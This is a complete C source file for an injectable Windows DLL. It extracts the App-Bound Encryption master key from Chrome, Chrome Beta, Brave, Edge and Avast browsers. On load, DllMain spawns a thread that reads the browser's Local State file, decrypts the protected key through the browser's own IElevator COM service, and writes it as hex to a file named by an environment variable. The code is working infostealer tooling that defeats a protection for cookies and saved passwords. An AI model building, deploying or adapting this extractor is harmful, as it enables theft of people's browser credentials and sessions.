/*
 * App-Bound Encryption key extractor (IElevator COM) for Chromium browsers.
 * Must run inside the target browser process (path validation).
 * Based on xaitax/Chrome-App-Bound-Encryption-Decryption.
 *
 * Env:
 *   JB_CHROME_ABE_RESULT     — output file path
 *   JB_CHROME_ABE_LOCALSTATE — Local State path
 *   JB_ABE_BROWSER           — chrome | chrome-beta | brave | edge | avast
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <wincrypt.h>
#include <objbase.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "crypt32.lib")

typedef HRESULT (STDMETHODCALLTYPE *DecryptDataFn)(
    void* self, BSTR ciphertext, BSTR* plaintext, DWORD* last_error);

typedef struct {
    const char* id;
    CLSID clsid;
    IID iid;
    int has_v2;
    IID iid_v2;
    /* vtable index of DecryptData after IUnknown */
    int decrypt_slot;
} BrowserAbe;

/* DecryptData slots (IUnknown = 0..2):
 * Chrome/Brave: RunRecovery=3 Encrypt=4 Decrypt=5  → slot 5
 * Edge: +3 EdgeBase methods → Decrypt=8
 * Avast: extended IElevatorChrome → Decrypt=13
 */
static const BrowserAbe BROWSERS[] = {
    {
        "chrome",
        {0x708860E0, 0xF641, 0x4611, {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}},
        {0x463ABECF, 0x410D, 0x407F, {0x8A, 0xF5, 0x0D, 0xF3, 0x5A, 0x00, 0x5C, 0xC8}},
        1,
        {0x1BF5208B, 0x295F, 0x4992, {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}},
        5
    },
    {
        "chrome-beta",
        {0xDD2646BA, 0x3707, 0x4BF8, {0xB9, 0xA7, 0x03, 0x86, 0x91, 0xA6, 0x8F, 0xC2}},
        {0xA2721D66, 0x376E, 0x4D2F, {0x9F, 0x0F, 0x90, 0x70, 0xE9, 0xA4, 0x2B, 0x5F}},
        1,
        {0xB96A14B8, 0xD0B0, 0x44D8, {0xBA, 0x68, 0x23, 0x85, 0xB2, 0xA0, 0x32, 0x54}},
        5
    },
    {
        "brave",
        {0x576B31AF, 0x6369, 0x4B6B, {0x85, 0x60, 0xE4, 0xB2, 0x03, 0xA9, 0x7A, 0x8B}},
        {0xF396861E, 0x0C8E, 0x4C71, {0x82, 0x56, 0x2F, 0xAE, 0x6D, 0x75, 0x9C, 0xE9}},
        1,
        {0x1BF5208B, 0x295F, 0x4992, {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}},
        5
    },
    {
        "edge",
        {0x1FCBE96C, 0x1697, 0x43AF, {0x91, 0x40, 0x28, 0x97, 0xC7, 0xC6, 0x97, 0x67}},
        {0xC9C2B807, 0x7731, 0x4F34, {0x81, 0xB7, 0x44, 0xFF, 0x77, 0x79, 0x52, 0x2B}},
        1,
        {0x8F7B6792, 0x784D, 0x4047, {0x84, 0x5D, 0x17, 0x82, 0xEF, 0xBE, 0xF2, 0x05}},
        8
    },
    {
        "avast",
        {0xEAD34EE8, 0x8D08, 0x4CA1, {0xAD, 0xA3, 0x64, 0x75, 0x43, 0x74, 0xD8, 0x11}},
        {0x7737BB9F, 0xBAC1, 0x4C71, {0xA6, 0x96, 0x7C, 0x82, 0xD7, 0x99, 0x4B, 0x6F}},
        0,
        {0},
        13
    },
};

static const BrowserAbe* find_browser(const char* id) {
    if (!id || !id[0]) id = "chrome";
    for (size_t i = 0; i < sizeof(BROWSERS) / sizeof(BROWSERS[0]); i++) {
        if (_stricmp(BROWSERS[i].id, id) == 0) return &BROWSERS[i];
    }
    return &BROWSERS[0];
}

static int read_file(const char* path, char** out, size_t* out_len) {
    FILE* f = fopen(path, "rb");
    if (!f) return 0;
    if (fseek(f, 0, SEEK_END) != 0) { fclose(f); return 0; }
    long sz = ftell(f);
    if (sz <= 0 || sz > 32 * 1024 * 1024) { fclose(f); return 0; }
    rewind(f);
    char* buf = (char*)malloc((size_t)sz + 1);
    if (!buf) { fclose(f); return 0; }
    if (fread(buf, 1, (size_t)sz, f) != (size_t)sz) {
        free(buf);
        fclose(f);
        return 0;
    }
    buf[sz] = 0;
    fclose(f);
    *out = buf;
    *out_len = (size_t)sz;
    return 1;
}

static int extract_json_string(const char* json, const char* key, char** out_b64) {
    char needle[128];
    snprintf(needle, sizeof(needle), "\"%s\":\"", key);
    const char* p = strstr(json, needle);
    if (!p) return 0;
    p += strlen(needle);
    const char* end = strchr(p, '"');
    if (!end) return 0;
    size_t len = (size_t)(end - p);
    char* b64 = (char*)malloc(len + 1);
    if (!b64) return 0;
    memcpy(b64, p, len);
    b64[len] = 0;
    *out_b64 = b64;
    return 1;
}

static int b64_to_bytes_skip4(const char* b64, BYTE** out, DWORD* out_len) {
    DWORD sz = 0;
    if (!CryptStringToBinaryA(b64, 0, CRYPT_STRING_BASE64, NULL, &sz, NULL, NULL) || sz <= 4) {
        return 0;
    }
    BYTE* buf = (BYTE*)malloc(sz);
    if (!buf) return 0;
    if (!CryptStringToBinaryA(b64, 0, CRYPT_STRING_BASE64, buf, &sz, NULL, NULL)) {
        free(buf);
        return 0;
    }
    *out_len = sz - 4;
    *out = (BYTE*)malloc(*out_len);
    if (!*out) { free(buf); return 0; }
    memcpy(*out, buf + 4, *out_len);
    free(buf);
    return 1;
}

static HRESULT call_decrypt(void* elevator, int slot, BSTR enc, BSTR* plain, DWORD* err) {
    void** vtbl = *(void***)elevator;
    DecryptDataFn fn = (DecryptDataFn)vtbl[slot];
    return fn(elevator, enc, plain, err);
}

static int decrypt_abe_key(const BrowserAbe* br, BYTE* enc, DWORD enc_len,
                           BYTE** key_out, DWORD* key_len) {
    HRESULT hr;
    void* elevator = NULL;
    BSTR bstr_enc = SysAllocStringByteLen((const char*)enc, enc_len);
    BSTR bstr_plain = NULL;
    DWORD com_err = 0;

    if (!bstr_enc) return 0;

    hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    if (FAILED(hr) && hr != RPC_E_CHANGED_MODE) {
        SysFreeString(bstr_enc);
        return 0;
    }

    if (br->has_v2) {
        hr = CoCreateInstance(&br->clsid, NULL, CLSCTX_LOCAL_SERVER, &br->iid_v2, &elevator);
    } else {
        hr = E_FAIL;
    }
    if (!br->has_v2 || hr == E_NOINTERFACE || FAILED(hr) || !elevator) {
        hr = CoCreateInstance(&br->clsid, NULL, CLSCTX_LOCAL_SERVER, &br->iid, &elevator);
    }
    if (FAILED(hr) || !elevator) {
        SysFreeString(bstr_enc);
        CoUninitialize();
        return 0;
    }

    CoSetProxyBlanket(elevator, RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT,
                      COLE_DEFAULT_PRINCIPAL, RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                      RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_DYNAMIC_CLOAKING);

    hr = call_decrypt(elevator, br->decrypt_slot, bstr_enc, &bstr_plain, &com_err);
    SysFreeString(bstr_enc);

    if (FAILED(hr) || !bstr_plain) {
        if (elevator) ((IUnknown*)elevator)->lpVtbl->Release(elevator);
        CoUninitialize();
        return 0;
    }

    *key_len = SysStringByteLen(bstr_plain);
    *key_out = (BYTE*)malloc(*key_len);
    if (!*key_out) {
        SysFreeString(bstr_plain);
        ((IUnknown*)elevator)->lpVtbl->Release(elevator);
        CoUninitialize();
        return 0;
    }
    memcpy(*key_out, bstr_plain, *key_len);
    SysFreeString(bstr_plain);
    ((IUnknown*)elevator)->lpVtbl->Release(elevator);
    CoUninitialize();
    return 1;
}

static void key_to_hex(const BYTE* key, DWORD len, char* hex, size_t hex_cap) {
    size_t pos = 0;
    for (DWORD i = 0; i < len && pos + 2 < hex_cap; i++) {
        pos += (size_t)snprintf(hex + pos, hex_cap - pos, "%02X", key[i]);
    }
    hex[pos] = 0;
}

static void write_result_file(const char* path, const char* line) {
    if (!path || !line) return;
    FILE* f = fopen(path, "wb");
    if (!f) return;
    fputs(line, f);
    fputc('\n', f);
    fclose(f);
}

static DWORD WINAPI worker(LPVOID param) {
    (void)param;
    const char* result_path = getenv("JB_CHROME_ABE_RESULT");
    const char* local_state = getenv("JB_CHROME_ABE_LOCALSTATE");
    const char* browser_id = getenv("JB_ABE_BROWSER");
    const BrowserAbe* br = find_browser(browser_id);

    if (!result_path || !local_state) {
        return 1;
    }

    char* json = NULL;
    size_t json_len = 0;
    if (!read_file(local_state, &json, &json_len)) {
        write_result_file(result_path, "ERR:Cannot read Local State");
        return 3;
    }

    char* b64 = NULL;
    if (!extract_json_string(json, "app_bound_encrypted_key", &b64)) {
        free(json);
        write_result_file(result_path, "ERR:app_bound_encrypted_key missing");
        return 4;
    }
    free(json);

    BYTE* enc = NULL;
    DWORD enc_len = 0;
    if (!b64_to_bytes_skip4(b64, &enc, &enc_len)) {
        free(b64);
        write_result_file(result_path, "ERR:invalid app_bound_encrypted_key");
        return 5;
    }
    free(b64);

    BYTE* key = NULL;
    DWORD key_len = 0;
    if (!decrypt_abe_key(br, enc, enc_len, &key, &key_len)) {
        free(enc);
        char err[96];
        snprintf(err, sizeof(err), "ERR:IElevator DecryptData failed (%s)", br->id);
        write_result_file(result_path, err);
        return 6;
    }
    free(enc);

    char hex[128];
    key_to_hex(key, key_len, hex, sizeof(hex));
    free(key);

    char line[160];
    snprintf(line, sizeof(line), "OK:%s", hex);
    write_result_file(result_path, line);
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinst, DWORD reason, LPVOID reserved) {
    (void)hinst;
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hinst);
        HANDLE th = CreateThread(NULL, 0, worker, NULL, 0, NULL);
        if (th) CloseHandle(th);
    }
    return TRUE;
}
